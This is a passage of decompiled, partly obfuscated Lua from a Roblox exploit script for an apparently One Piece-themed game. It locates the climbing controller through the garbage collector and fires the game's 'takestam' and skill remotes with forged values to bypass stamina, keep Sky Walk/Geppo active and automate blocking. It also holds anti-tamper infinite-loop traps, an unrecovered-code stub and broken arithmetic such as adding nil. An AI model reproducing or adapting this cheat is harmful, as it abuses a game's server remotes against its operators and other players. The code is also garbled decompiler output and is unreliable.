end)(r137, r25))
if getgenv().EnableVisualRaycast == r0 then
	getgenv().EnableVisualRaycast = false
end
local r27_6 = (function(upv1)
	return function(r34, r35, r36)
		if getgenv().EnableVisualRaycast then
			local part = Instance.new("Part")
			part.Anchored = true
			part.CanCollide = false
			part.CanQuery = false
			part.CastShadow = false
			part.Material = Enum.Material.Neon
			if not r36 then
				r36 = Color3.new(1, 0, 0)
			end
			part.Color = r36
			part.Size = Vector3.new(0.05, 0.05, r35.Magnitude)
			part.CFrame = CFrame.lookAt(r34, r34 + r35) * CFrame.new(0, 0, -r35.Magnitude / 2)
			part.Parent = workspace
			game:GetService("Debris"):AddItem(part, 0.05)
			return
		end
		if not (upv1 < 4206) then
			return
		end
		while true do
		end
	end
end)("CoreGui")
r28_5 = r0
r29_3 = {}
r6_78 = (function(upv1)
	return function(r24)
		local character = upv1.Character
		for _, r3_1 in pairs(r24) do
			if typeof(r3_1) ~= "Instance" then
				continue
			end
			if r3_1:IsA("Model") and r3_1 ~= character and r3_1:FindFirstChild("Humanoid") then
				return false
			end
			if r3_1:IsA("Player") and r3_1 ~= upv1 then
				return false
			end
		end
		return true
	end
end)(r22)
getgenv().climbControllerIsOurs = r6_78
getgenv().ClimbScanTimeout = getgenv().ClimbScanTimeout or 20
getgenv().ClimbScanRejected = 0
r7_47 = os.clock()
while true do
	if task.wait(0.25) then
		r9_27 = getgc(true)
		r10_21 = os.clock() + 0.002
		stateI758 += stateS758
		if stateS758 > 0 and stateI758 <= stateL758 or stateS758 <= 0 and stateI758 >= stateL758 then
			r4_91 = stateI758
			r139_1 = r9_27[r4_91]
			local function updateClimbScanRejected()
				if (r4_91 % 512 ~= 0) or not (r10_21 < os.clock()) then
					stateI758 += stateS758
					if stateS758 > 0 and stateI758 <= stateL758 or stateS758 <= 0 and stateI758 >= stateL758 then
						r4_91 = stateI758
						r139_1 = r9_27[r4_91]
						if ((((type(r139_1) == "table") and (rawget(r139_1, "Handler"))) and (rawget(r139_1, "Utils"))) and (rawget(r139_1, "ClimbingObject"))) and not (r29_3[r139_1]) then
							r29_3[r139_1] = true
							if r6_78(r139_1) then
								r28_5 = r139_1
								return 1
							else
								getgenv().ClimbScanRejected = (getgenv().ClimbScanRejected or 0) + 1
								return 2
							end
						else
							return 2
						end
					else
						return 1
					end
				else
					task.wait()
					r10_21 = os.clock() + 0.002
					if R_1 <= 0 then
						if v_1 >= q_1 then
							r4_91 = v_1
							r139_1 = r9_27[r4_91]
							if ((((type(r139_1) == "table") and (rawget(r139_1, "Handler"))) and (rawget(r139_1, "Utils"))) and (rawget(r139_1, "ClimbingObject"))) and not (r29_3[r139_1]) then
								r29_3[r139_1] = true
								if r6_78(r139_1) then
									r28_5 = r139_1
									return 1
								else
									getgenv().ClimbScanRejected = (getgenv().ClimbScanRejected or 0) + 1
									return 2
								end
							else
								return 2
							end
						else
							return 1
						end
					else
						if v_1 <= q_1 then
							r4_91 = v_1
							r139_1 = r9_27[r4_91]
							if ((((type(r139_1) == "table") and (rawget(r139_1, "Handler"))) and (rawget(r139_1, "Utils"))) and (rawget(r139_1, "ClimbingObject"))) and not (r29_3[r139_1]) then
								r29_3[r139_1] = true
								if r6_78(r139_1) then
									r28_5 = r139_1
									return 1
								else
									getgenv().ClimbScanRejected = (getgenv().ClimbScanRejected or 0) + 1
									return 2
								end
							else
								return 2
							end
						else
							return 1
						end
					end
				end
			end
			if ((((type(r139_1) == "table") and (rawget(r139_1, "Handler"))) and (rawget(r139_1, "Utils"))) and (rawget(r139_1, "ClimbingObject"))) and not (r29_3[r139_1]) then
				r29_3[r139_1] = true
				if r6_78(r139_1) then
					r28_5 = r139_1
				else
					getgenv().ClimbScanRejected = (getgenv().ClimbScanRejected or 0) + 1
					while true do
						local exitBranch = updateClimbScanRejected()
						if exitBranch == 1 then
							break
						elseif exitBranch == 2 then
							continue
						end
					end
				end
			else
				while true do
					local exitBranch = updateClimbScanRejected()
					if exitBranch == 1 then
						break
					elseif exitBranch == 2 then
						continue
					end
				end
			end
		else
		end
	else
		break
	end
	if r28_5 then
		break
	end
	r2_161 = os.clock() - r7_47
	r3_119 = getgenv().ClimbScanTimeout
	if r3_119 then
		if r3_119 < r2_161 then
			break
		end
	elseif r2_161 > 20 then
		break
	end
end
do
	do
		r30_4 = (function(upv1)
			return function(...)
				pcall(function()
					if not (upv1) then return end
					local s10 = rawget(upv1, "ClimbingObject")
					if not (s10 and s10.Enabled == true) then return end
					local localPlayer = game.Players.LocalPlayer
					if localPlayer and localPlayer:FindFirstChild("Backpack") and localPlayer.Backpack:FindFirstChild("InputCallbacks") then
						local climb = localPlayer.Backpack.InputCallbacks:FindFirstChild("Climb")
						if climb then
							local s4_2 = require(climb)
							if s4_2 and s4_2.PC_Activate then
								s4_2.PC_Activate(upv1)
							end
						end
					end
					local character
					if not (s10.Enabled ~= true) then
						s10.Enabled = false
						if s10.stop then
							s10:stop()
						end
						_G.canuse = true
					end
					if localPlayer then
						character = localPlayer.Character
						if character then
							for _, s6_2 in ipairs(character:GetChildren()) do
								if s6_2:IsA("BasePart") then
									s6_2.CollisionGroup = "Players"
								end
							end
							return
						end
					end
				end)
			end
		end)(r28)
		getgenv().StopClimbing = r30_4
		local r31_4 = function(...)
			local r7
			if r28 then
				r7 = rawget(r28, "ClimbingObject")
				r7 = r7 or nil
			else
				r7 = nil
			end
			if type(r7) ~= "table" then
				return false, nil
			end
			return rawget(r7, "Enabled") == true, r7
		end
		r32_2 = function(...)
			local r6_1 = r130:FindFirstChild("Stats" .. game.Players.LocalPlayer.Name)
			if r6_1 then
				local Skills = r6_1:FindFirstChild("Skills")
				local Stats = r6_1:FindFirstChild("Stats")
				local r8_2
				local function computeResult3()
					if r8_2 == "Kamishiki" then
						if r65 <= 7699 then
							while true do
							end
						end
						return 3, true
					end
				end
				if Skills then
					if Skills:FindFirstChild("skyWalk") and (Skills.skyWalk.Value == true) then
						return true
					end
					if Stats and Stats:FindFirstChild("FightingStyle") then
						r8_2 = Stats.FightingStyle.Value
						if r8_2 ~= "Rokushiki" then
							if r8_2 ~= "BlackLeg" then
								local exitBranch, v1 = computeResult3()
								if exitBranch == 3 then
									return v1
								end
							elseif Skills then
								if Skills:FindFirstChild("BlackLeg") and Skills.BlackLeg.Value >= 3 then
									return true
								end
							elseif r8_2 == "Kamishiki" then
								if r65 <= 7699 then
									while true do
									end
								end
								return true
							end
						elseif Skills then
							if Skills:FindFirstChild("Rokushiki") and (Skills.Rokushiki.Value >= 4) then
								return true
							end
						end
					end
				elseif Stats then
					if Stats:FindFirstChild("FightingStyle") then
						r8_2 = Stats.FightingStyle.Value
						if r8_2 ~= "Rokushiki" then
							if r8_2 ~= "BlackLeg" then
								local exitBranch, v1 = computeResult3()
								if exitBranch == 3 then
									return v1
								end
							elseif Skills then
								if Skills:FindFirstChild("BlackLeg") and (Skills.BlackLeg.Value >= 3) then
									return true
								end
							elseif r8_2 == "Kamishiki" then
								if r65 <= 7699 then
									while true do
									end
								end
								return true
							end
						elseif Skills then
							if Skills:FindFirstChild("Rokushiki") and (Skills.Rokushiki.Value >= 4) then
								return true
							end
						end
					end
				end
				return false
			end
			return false
		end
		getgenv().HasGeppo = r32_2
		getgenv().DashStamCooldown = getgenv().DashStamCooldown or 0.35
		getgenv().LastDashStam = getgenv().LastDashStam or 0
		local r33_3 = function(...)
			local r2_1 = os.clock() - (getgenv().LastDashStam or 0)
			local dashStamCooldown = getgenv().DashStamCooldown
			if dashStamCooldown then
				if r2_1 < dashStamCooldown then
					return false
				end
			elseif r2_1 < 0.35 then
				return false
			end
			getgenv().LastDashStam = os.clock()
			return true
		end
		local r34_3 = (function(upv1, upv2, upv4)
			return function(r14)
				if not (upv1()) then return end
				pcall(function()
					if not (upv2:FindFirstChild("Events")) then return end
					local takestam = upv2.Events:FindFirstChild("takestam")
					if not (takestam) then return end
					local s7 = takestam
					local fireServer = takestam.FireServer
					local s10 = r14
					if not r14 then
						if not (upv4) then
							s10 = CFrame.new()
							fireServer(s7, 0.505, "dash", s10)
							return
						end
						s10 = upv4.CFrame or CFrame.new()
					end
					fireServer(s7, 0.505, "dash", s10)
					return
				end)
				return
			end
		end)(r33, r130, r133)
		getgenv().FireDashStam = r34_3
		local r35_2 = (function(upv1, upv2, upv3, upv5)
			return function(...)
				if not (upv1()) then return end
				pcall(function()
					local s10 = upv2.Character
					local humanoidRootPart, s9, s10_1, s12, position, s11, s9_1, s17, takestam
					if s10 then
						humanoidRootPart = s10:FindFirstChild("HumanoidRootPart")
						if humanoidRootPart then
							s9 = RaycastParams.new()
							s9.FilterDescendantsInstances = { s10 }
							s9.FilterType = Enum.RaycastFilterType.Exclude
							s10_1 = workspace:Raycast(humanoidRootPart.Position, Vector3.new(0, -500, 0), s9)
							if s10_1 then
								s12 = CFrame.new
								position = s10_1.Position
								s11 = Vector3.new
								s9_1 = 3
								s17 = s12(position + s11(0, s9_1, 0))
								if s17 then
									if upv5:FindFirstChild("Events") then
										takestam = upv5.Events:FindFirstChild("takestam")
										if takestam then
											takestam:FireServer(1.125, "dash", s17)
											return
										end
									end
									return
								end
								s17 = humanoidRootPart.CFrame
								if upv5:FindFirstChild("Events") then
									takestam = upv5.Events:FindFirstChild("takestam")
									if takestam then
										takestam:FireServer(1.125, "dash", s17)
										return
									end
								end
								return
							end
							s17 = humanoidRootPart.CFrame
							if upv5:FindFirstChild("Events") then
								takestam = upv5.Events:FindFirstChild("takestam")
								if takestam then
									takestam:FireServer(1.125, "dash", s17)
									return
								end
							end
							return
						end
					else
						s10 = upv3
						if s10 then
							humanoidRootPart = s10:FindFirstChild("HumanoidRootPart")
							if humanoidRootPart then
								s9 = RaycastParams.new()
								s9.FilterDescendantsInstances = { s10 }
								s9.FilterType = Enum.RaycastFilterType.Exclude
								s10_1 = workspace:Raycast(humanoidRootPart.Position, Vector3.new(0, -500, 0), s9)
								if s10_1 then
									s12 = CFrame.new
									position = s10_1.Position
									s11 = Vector3.new
									s9_1 = 3
									s17 = s12(position + s11(0, s9_1, 0))
									if not s17 then
										s17 = humanoidRootPart.CFrame
										if upv5:FindFirstChild("Events") then
											takestam = upv5.Events:FindFirstChild("takestam")
											if takestam then
												takestam:FireServer(1.125, "dash", s17)
												return
											end
										end
										return
									end
								else
									s17 = humanoidRootPart.CFrame
								end
								if upv5:FindFirstChild("Events") then
									takestam = upv5.Events:FindFirstChild("takestam")
									if takestam then
										takestam:FireServer(1.125, "dash", s17)
										return
									end
								end
								return
							end
						end
					end
				end)
				return
			end
		end)(r33, r22, r23, r130)
		getgenv().BypassStamina = r35_2
		r1_2 = r1_1 + nil
		getgenv().VelocityClamp = getgenv().VelocityClamp ~= false
		getgenv().MaxAngularVelocity = getgenv().MaxAngularVelocity or 40
		getgenv().VelocityClamped = 0
		getgenv().SpinClamped = 0
		getgenv().PeakVelocitySeen = 0
		task.spawn((function(upv1, upv2, upv3)
			return function(...)
				upv1.Heartbeat:Connect(function()
					if getgenv().VelocityClamp == false then return end
					local character = upv2.Character
					if character then
						local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
						if humanoidRootPart then
							if humanoidRootPart.Parent then
								local s6 = getgenv().MaxVelocity
								if not s6 then
									s6 = math.max(upv3() * 2, 120)
								end
								local assemblyLinearVelocity = humanoidRootPart.AssemblyLinearVelocity
								local magnitude = assemblyLinearVelocity.Magnitude
								local peakVelocitySeen = getgenv().PeakVelocitySeen
								if peakVelocitySeen then
									if peakVelocitySeen < magnitude then
										getgenv().PeakVelocitySeen = magnitude
										if s6 < magnitude then
											humanoidRootPart.AssemblyLinearVelocity = assemblyLinearVelocity.Unit * s6
											getgenv().VelocityClamped = (getgenv().VelocityClamped or 0) + 1
										end
									elseif s6 < magnitude then
										humanoidRootPart.AssemblyLinearVelocity = assemblyLinearVelocity.Unit * s6
										getgenv().VelocityClamped = (getgenv().VelocityClamped or 0) + 1
									end
								elseif magnitude > 0 then
									getgenv().PeakVelocitySeen = magnitude
									if s6 < magnitude then
										humanoidRootPart.AssemblyLinearVelocity = assemblyLinearVelocity.Unit * s6
										getgenv().VelocityClamped = (getgenv().VelocityClamped or 0) + 1
									end
								elseif s6 < magnitude then
									humanoidRootPart.AssemblyLinearVelocity = assemblyLinearVelocity.Unit * s6
									getgenv().VelocityClamped = (getgenv().VelocityClamped or 0) + 1
								end
								local s2_3 = getgenv().MaxAngularVelocity or 40
								local assemblyAngularVelocity = humanoidRootPart.AssemblyAngularVelocity
								if s2_3 < assemblyAngularVelocity.Magnitude then
									humanoidRootPart.AssemblyAngularVelocity = assemblyAngularVelocity.Unit * s2_3
									getgenv().SpinClamped = (getgenv().SpinClamped or 0) + 1
									return
								end
								return
							end
							return
						end
					end
					return
				end)
			end
		end)(r132, r22, r36))
		local r37_3 = (function(upv1)
			return function(...)
				local character = upv1.Character
				if not character then
					return false
				end
				if character:FindFirstChild("Blocking") then
					return true
				end
				if character:FindFirstChild("Block") then
					return true
				end
				local r5_1, r6 = pcall(function()
					return character:GetAttribute("Blocking")
				end)
				if r5_1 and r6 == true then
					return true
				end
				return false
			end
		end)(r22)
		getgenv().localPlayerIsBlocking = r37_3
		getgenv().BlockTrustReturn = getgenv().BlockTrustReturn ~= false
		getgenv().BlockReturnTrust = getgenv().BlockReturnTrust or 0.5
		getgenv().BlockConfirmedAt = 0
		getgenv().BlockSends = 0
		getgenv().BlockConfirms = 0
		getgenv().LogBlocking = getgenv().LogBlocking == true
		local blockReturnConfirms = function(r3)
			if getgenv().BlockTrustReturn ~= false then
				if r3 ~= true then
					if typeof(r3) ~= "Instance" then
						return false
					end
					return true
				end
				return true
			end
			return false
		end
		r1_3 = r1_2 + 1114039670
		getgenv().blockReturnConfirms = blockReturnConfirms
		local r2_169 = (function(upv1, upv2)
			return function(...)
				if upv1() then
					return true, "the Blocking flag is up"
				end
				local r2_1 = tick() - (getgenv().BlockConfirmedAt or 0)
				local blockReturnTrust = getgenv().BlockReturnTrust
				local function checkRemoteBlocking()
					if not (upv2 <= 4187) then
						return 3, true, "the remote returned a Blocking object"
					end
					while true do
					end
				end
				if blockReturnTrust then
					if r2_1 <= blockReturnTrust then
						local exitBranch, v1, v2 = checkRemoteBlocking()
						if exitBranch == 3 then
							return v1, v2
						end
					end
				elseif r2_1 <= 0.5 then
					local exitBranch, v1, v2 = checkRemoteBlocking()
					if exitBranch == 3 then
						return v1, v2
					end
				end
				return false, "no confirmation"
			end
		end)(r37, "CoreGui")
		getgenv().blockConfirmed = r2_169
		local r2_170 = (function(upv2, upv3)
			return function(...)
				local r2 = { true, "Melee", true }
				getgenv().BlockSends = (getgenv().BlockSends or 0) + 1
				local r3_1, r4 = pcall(function()
					return upv2.Events.Block:InvokeServer(unpack(r2))
				end)
				if r3_1 then
					if upv3(r4) then
						getgenv().BlockConfirmedAt = tick()
						getgenv().BlockConfirms = (getgenv().BlockConfirms or 0) + 1
						local logBlocking = getgenv().LogBlocking
					else
						local logBlocking = getgenv().LogBlocking
					end
					if r4 then
						return r4
					end
				else
					local logBlocking = getgenv().LogBlocking
				end
				return nil
			end
		end)(r130, r38)
		local r3_122 = (function(upv2, upv3)
			return function(...)
				local r2 = { false, "Melee", false }
				getgenv().BlockConfirmedAt = 0
				local r3, r4 = pcall(function()
					if not (upv2 <= 7692) then
						return upv3.Events.Block:InvokeServer(unpack(r2))
					end
					while true do
					end
				end)
				if r3 and r4 then
					return r4
				end
				return nil
			end
		end)(r65, r130)
		getgenv().DoBlock = r2_170
		getgenv().DoUnBlock = r3_122
		getgenv().NoAttackWhileBlocking = getgenv().NoAttackWhileBlocking ~= false
		getgenv().AttacksSkippedBlocking = 0
		local r39_3 = (function(upv1, upv2)
			return function(...)
				if upv1(61) < 1771 then
					if getgenv().NoAttackWhileBlocking ~= false then
						if upv2() then
							getgenv().AttacksSkippedBlocking = (getgenv().AttacksSkippedBlocking or 0) + 1
							return true
						end
						return false
					end
					return false
				end
				while true do
				end
			end
		end)(r163, r37)
		getgenv().blockingHoldsAttack = r39_3
		if getgenv().BossHitDelayDynamic == r0 then
			getgenv().BossHitDelayDynamic = true
		end
		getgenv().HitWaitJitterMin = getgenv().HitWaitJitterMin or 10
		getgenv().HitWaitJitterMax = getgenv().HitWaitJitterMax or 35
		getgenv().HitJitter = getgenv().HitJitter or 0
		getgenv().PingSeen = r0
		getgenv().PingHigh = r0
		getgenv().HitPingBuffer = r0
		getgenv().HitWaitPingRef = r0
		getgenv().HitWaitPingMax = r0
		getgenv().HitWaitFloor = r0
		local r41_2 = (function(upv1)
			return function(...)
				return upv1(getgenv().HitDelay)
			end
		end)(r40)
		local r3_123 = function(...)
			while task.wait(1) do
				if getgenv().BossHitDelayDynamic then
					local r2, r3 = pcall(function()
						return game:GetService("Stats").Network.ServerStatsItem["Data Ping"]:GetValue()
					end)
					local r4 = getgenv()
					if r2 then
						if type(r3) == "number" then
							r3 = r3 or nil
						else
							r3 = nil
						end
					else
						r3 = nil
					end
					r4.PingSeen = r3
					getgenv().HitJitter = math.random(getgenv().HitWaitJitterMin or 10, getgenv().HitWaitJitterMax or 35) / 1000
				else
					getgenv().HitJitter = 0
				end
			end
		end
		task.spawn(r3_123)
		local r42_3 = (function(upv1, upv2, upv3, upv4)
			return function(r4)
				local localPlayer = game.Players.LocalPlayer
				local character = localPlayer.Character
				local r12, r6, r2_1
				if character then
					r12 = character
					r6 = r12:FindFirstChild("HumanoidRootPart")
				else
					r12 = upv1
					if r12 then
						r6 = r12:FindFirstChild("HumanoidRootPart")
					else
						r6 = r12
					end
				end
				if r4 then
					r2_1 = r4
				elseif r6 then
					r2_1 = r6.CFrame or CFrame.new()
				else
					r2_1 = CFrame.new()
				end
				if not (upv2()) then return end
				if upv3() then
					pcall(function()
						local s6 = upv4:FindFirstChild("Stats" .. localPlayer.Name)
						local s10_1
						if s6 then
							s10_1 = s6:FindFirstChild("Stats")
							s6 = s6:FindFirstChild("Skills")
						else
							s10_1 = s6
						end
						local s3 = CFrame.lookAt
						local position = r2_1.Position
						local s16 = r2_1.Position + r2_1.LookVector
						local s4 = Vector3.new(0, 5, 0)
						local s8_1 = s3(position, s16 + s4)
						if not (upv4:FindFirstChild("Events")) then return end
						local skill = upv4.Events:FindFirstChild("Skill")
						if not (skill) then return end
						local skyWalk, s3_2, s3_3
						local function invokeSkyWalk2()
							if s10_1 ~= "BlackLeg" then
								if s10_1 ~= "Kamishiki" then
									if s6 then
										skyWalk = s6:FindFirstChild("skyWalk")
										while true do
											if skyWalk then
												s3_2 = s6.skyWalk.Value
												s6 = true
												s3_3 = s3_2 == s6
												s4 = not s4
												if s4 then
													continue
												end
												break
											end
											return
										end
										if s3_3 then
											skill:InvokeServer("Sky Walk2", { char = r12, cf = s8_1 })
										end
										return
									end
									return
								end
								skill:InvokeServer("KamishikiGeppo", { char = r12, cf = s8_1 })
								return
							end
							skill:InvokeServer("Sky Walk", { char = r12, cf = s8_1 })
							return
						end
						if s10_1 then
							local fightingStyle = s10_1:FindFirstChild("FightingStyle")
							if fightingStyle then
								s10_1 = s10_1.FightingStyle.Value
								if s10_1 ~= "Rokushiki" then
									if s10_1 ~= "BlackLeg" then
										if s10_1 ~= "Kamishiki" then
											if s6 then
												skyWalk = s6:FindFirstChild("skyWalk")
												while skyWalk do
													s3_2 = s6.skyWalk.Value
													s6 = true
													s3_3 = s3_2 == s6
													s4 = not s4
													if s4 then
														continue
													end
													if s3_3 then
														skill:InvokeServer("Sky Walk2", { char = r12, cf = s8_1 })
													end
													return
												end
											end
											return
										end
										skill:InvokeServer("KamishikiGeppo", { char = r12, cf = s8_1 })
										return
									end
									skill:InvokeServer("Sky Walk", { char = r12, cf = s8_1 })
									return
								end
							else
								s10_1 = fightingStyle
								if s10_1 ~= "Rokushiki" then
									return invokeSkyWalk2()
								end
							end
						elseif s10_1 ~= "Rokushiki" then
							return invokeSkyWalk2()
						end
						skill:InvokeServer("Geppo", { char = r12, cf = s8_1 })
						return
					end)
					return
				end
				pcall(function()
					if upv4:FindFirstChild("Events") then
						local takestam = upv4.Events:FindFirstChild("takestam")
						if takestam then
							takestam:FireServer(0.505, "dash", r2_1)
							return
						end
					end
				end)
				return
			end
		end)(r23, r33, r32, r130)
		getgenv().TriggerGeppoOrStam = r42_3
		local r2_177 = getgenv
		r800001_2 = bit32.band(r4_101, 1538349563)
		r2_177().SkyWalkKeepAlive = getgenv().SkyWalkKeepAlive ~= false
		getgenv().SkyWalkRate = getgenv().SkyWalkRate or 0.1
		getgenv().StamKeepAlive = getgenv().StamKeepAlive ~= false
		getgenv().StamKeepRate = getgenv().StamKeepRate or 0.15
		getgenv().KeepAliveOnlyWhileTweening = getgenv().KeepAliveOnlyWhileTweening ~= false
		getgenv().SkyWalkFires = 0
		getgenv().StamFires = 0
		local r43_6 = (function(upv1)
			return function(...)
				if getgenv().KeepAliveOnlyWhileTweening ~= false then
					local r4 = upv1
					if upv1 then
						return upv1.Enabled == true
					end
					return r4
				end
				return true
			end
		end)(r69)
		task.spawn((function(upv1, upv2, upv3, upv4, upv6)
			return function(...)
				while task.wait(getgenv().SkyWalkRate or 0.1) do
					if not (getgenv().SkyWalkKeepAlive ~= false and upv1()) then continue end
					local character = upv2.Character
					local r11, r3_1
					if character then
						r11 = character:FindFirstChild("HumanoidRootPart")
						r3_1 = character:FindFirstChildOfClass("Humanoid")
					else
						r11 = character
						r3_1 = character
					end
					if (not r11 or not r3_1 or r3_1.Health <= 0 or not upv3()) then continue end
					getgenv().SkyWalkFires = (getgenv().SkyWalkFires or 0) + 1
					pcall(function()
						local s6 = upv4:FindFirstChild("Stats" .. upv2.Name)
						local s10_1
						if s6 then
							s10_1 = s6:FindFirstChild("Stats")
							s6 = s6:FindFirstChild("Skills")
						else
							s10_1 = s6
						end
						if not (upv4:FindFirstChild("Events")) then return end
						local skill = upv4.Events:FindFirstChild("Skill")
						if not (skill) then return end
						local cFrame = r11.CFrame
						local s4 = CFrame.lookAt(cFrame.Position, cFrame.Position + cFrame.LookVector + Vector3.new(0, 5, 0))
						local function invokeSkyWalk22()
							if s10_1 ~= "BlackLeg" then
								if s10_1 ~= "Kamishiki" then
									if s6 then
										if s6:FindFirstChild("skyWalk") and s6.skyWalk.Value == true then
											skill:InvokeServer("Sky Walk2", { char = character, cf = s4 })
										end
										return
									end
									return
								end
								skill:InvokeServer("KamishikiGeppo", { char = character, cf = s4 })
								return
							end
							skill:InvokeServer("Sky Walk", { char = character, cf = s4 })
							return
						end
						if s10_1 then
							local fightingStyle = s10_1:FindFirstChild("FightingStyle")
							if fightingStyle then
								s10_1 = s10_1.FightingStyle.Value
							else
								s10_1 = fightingStyle
							end
							if s10_1 ~= "Rokushiki" then
								return invokeSkyWalk22()
							end
						elseif s10_1 ~= "Rokushiki" then
							return invokeSkyWalk22()
						end
						skill:InvokeServer("Geppo", { char = character, cf = s4 })
						return
					end)
				end
				if upv6 then
					return
				end
			end
		end)(r43, r22, r32, r130, "DevConsoleWindow"))
		task.spawn((function(upv2, upv3, upv4)
			return function(...)
				while task.wait(getgenv().StamKeepRate or 0.15) do
					if not (getgenv().StamKeepAlive ~= false and upv2()) then continue end
					local r13 = upv3.Character
					local r3_1
					if r13 then
						r3_1 = r13:FindFirstChild("HumanoidRootPart")
						r13 = r13:FindFirstChildOfClass("Humanoid")
					else
						r3_1 = r13
					end
					if (not r3_1 or not r3_1.Parent or not (r13 and not (r13.Health <= 0))) then continue end
					getgenv().StamFires = (getgenv().StamFires or 0) + 1
					pcall(function()
						if upv4:FindFirstChild("Events") then
							local takestam = upv4.Events:FindFirstChild("takestam")
							if takestam then
								takestam:FireServer(1.125, "dash", r3_1.CFrame)
								return
							end
						end
					end)
				end
			end
		end)(r43, r22, r130))
		getgenv().FaceMouseGap = getgenv().FaceMouseGap or 0.25
		getgenv().LastFaceMouseSend = 0
		getgenv().FaceMouseModuleWorks = r0
		r1_4 = r1_3 + r800001_2
		getgenv().FaceMouseProbing = false
		getgenv().FaceMouseByRemote = 0
		pcall((function(upv1)
			return function(...)
				upv1 = getrenv()._G
			end
		end)(r44))
		local r45_4 = (function(upv1)
			return function(...)
				local r10 = upv1.Character
				if r10 then
					r10 = r10:FindFirstChild("HumanoidRootPart")
				end
				local r7 = r10 ~= nil
				if r7 then
					return r10:FindFirstChildOfClass("AlignOrientation") ~= nil
				end
				return r7
			end
		end)(r22)
		r46_4 = (function(upv2)
			return function(...)
				local r3_1 = os.clock() - (getgenv().LastFaceMouseSend or 0)
				local faceMouseGap = getgenv().FaceMouseGap
				if faceMouseGap then
					if r3_1 < faceMouseGap then
						return
					end
				elseif r3_1 < 0.25 then
					return
				end
				getgenv().LastFaceMouseSend = os.clock()
				getgenv().FaceMouseByRemote = (getgenv().FaceMouseByRemote or 0) + 1
				pcall(function()
					local events = upv2:FindFirstChild("Events")
					if events then
						local s6_1 = events:FindFirstChild("\247\240\242\244\220\254\228\226\244")
						if s6_1 then
							s6_1:FireServer(true)
							return
						end
					end
				end)
			end
		end)(r130)
		local r47_3 = (function(upv1, upv3, upv4)
			return function(r13)
				upv1.FaceMouse = r13
				if r13 then
					if getgenv().FaceMouseModuleWorks ~= true then
						if getgenv().FaceMouseModuleWorks ~= false then
							if getgenv().FaceMouseProbing then
								return true
							end
							getgenv().FaceMouseProbing = true
							task.spawn(function()
								local s2 = os.clock() + 0.5
								repeat
									task.wait()
								until upv4() or os.clock() >= s2
								getgenv().FaceMouseModuleWorks = upv4()
								if not upv4() then
									upv3()
								end
								getgenv().FaceMouseProbing = false
							end)
							return true
						end
						upv3()
						return true
					end
					return true
				end
				return true
			end
		end)(r44, "a", r45)
		local r48_3 = (function(upv1)
			return function(...)
				return upv1(false)
			end
		end)(r47)
		r800002_3 = bit32.band(t2617_11640_3[1] * t2617_11640_5[1] + bit32.lshift(bit32.band(t2617_11640_3[1] * bit32.rshift(t2617_11640_2[1], 16) + t2617_11640_4[1] * t2617_11640_5[1], 65535), 16), 4294967295)
		getgenv().YUpCheck = getgenv().YUpCheck ~= false
		getgenv().YUpMinRise = getgenv().YUpMinRise or 3
		getgenv().YUpLog = getgenv().YUpLog ~= false
		getgenv().YUpLogRate = getgenv().YUpLogRate or 2
		getgenv().YUpBlocked = 0
		r800001_3 = r1_4
		getgenv().YUpNotWhileFishing = getgenv().YUpNotWhileFishing ~= false
		r2_186 = getgenv()
		r4_107 = tonumber
		r6_80 = getgenv().TpFaceMouseHold
		if r800002_3 == 100531941 then
			r90_2(r127_3)
		else
			r4_107 = r4_107(r6_80)
		end
		if not (r4_107) then
			r4_107 = 0.1
		end
		r2_186.TpFaceMouseHold = r4_107
		getgenv().TpFaceMouseOn = 0
		local r49_4 = (function(upv1)
			return function(...)
				if getgenv().YUpNotWhileFishing then
					if getgenv().IsFishing then
						return false
					end
					if getgenv().FishingBusy then
						return false
					end
				end
				local r3 = getgenv()
				local yUpRequests = getgenv().YUpRequests
				r3.YUpRequests = (yUpRequests or 0) + 1
				return upv1(true)
			end
		end)(r47)
		local r79_1 = (function(upv2, upv3, upv4)
			return function(r27, r28)
				if getgenv().YUpCheck ~= false then
					if r27 then
						if r27.Parent then
							if r28 then
								local r1 = r28.Y - r27.Position.Y
								local yUpMinRise = getgenv().YUpMinRise
								if yUpMinRise then
									if r1 <= yUpMinRise then
										upv3()
										return r28
									end
								elseif r1 <= 3 then
									upv3()
									return r28
								end
								upv4()
								if not getgenv().YUpUsed then
								end
								ScrollBlockReason = nil
								error("code not recovered")
							end
							if upv2 then
								return r28
							end
							return
						end
						if upv2 then
							return r28
						end
						return
					end
					if upv2 then
						return r28
					end
					return
				end
				return r28
			end
		end)(r167, r48, "k")
		getgenv().SpotBlockedMaxParts = getgenv().SpotBlockedMaxParts or 12
		r2_188 = getgenv()
		r4_109 = getgenv().TweenGroundDeadzone
		if not (r4_109) then
			r800002_3 = r800002_3 // r1_4 + 3576171575
			r4_109 = 2.5
		end
		r2_188.TweenGroundDeadzone = r4_109
		getgenv().SpotsResolved = 0
		local isSpotBlocked = function(r24, r25)
			if not r24 then
				return false
			end
			local r2 = false
			pcall(function()
				local s7 = OverlapParams.new()
				s7.FilterType = Enum.RaycastFilterType.Exclude
				local s4 = r25
				if not r25 then
					s4 = {}
				end
				s7.FilterDescendantsInstances = s4
				local spotBlockedMaxParts = getgenv().SpotBlockedMaxParts
				s7["\0255,\0045& '"] = spotBlockedMaxParts or 12
				for _, s4_2 in ipairs(workspace:GetPartBoundsInRadius(r24, 2.6, s7)) do
					if s4_2.CanCollide then
						if s4_2.Transparency < 1 then
							r2 = true
							return
						end
						continue
					end
				end
			end)
			return r2
		end
		getgenv().isSpotBlocked = isSpotBlocked
		local r81_1 = (function(upv2, upv3)
			return function(r16, r17, r18)
				if not r16 then
					return r16
				end
				r18 = r18 or 30
				local r8 = 0
				local r21 = r16
				if r8 < r18 and upv2(r21, r17) then
					repeat
						r21 += Vector3.new(0, 3, 0)
						r8 += 3
					until not (r8 < r18 and upv2(r21, r17))
				end
				if upv2(r21, r17) then
					return r16
				end
				if not (r8 > 0) then
					return r21
				end
				if upv3(2700) > 10100 then
					getgenv().SpotsResolved = (getgenv().SpotsResolved or 0) + 1
					return r21
				end
				while true do
				end
			end
		end)("Image", r163)
		r1_5 = r1_4 + r800001_3
		getgenv().resolveClearPosition = r81_1
		local availableHeadroom = function(r27, r28, r29)
			r28 = r28 or 10
			local r31 = workspace:Raycast(r27, Vector3.new(0, r28 + 3, 0), r29)
			if r31 then
				return math.clamp(r31.Position.Y - r27.Y - 3, 0, r28)
			end
			return r28
		end
		getgenv().availableHeadroom = availableHeadroom
		local snapGroundY = function(arg1, r5, r6)
			if r5 then
				if r5.Parent then
					local r2 = math.abs(r6.Y - r5.Position.Y)
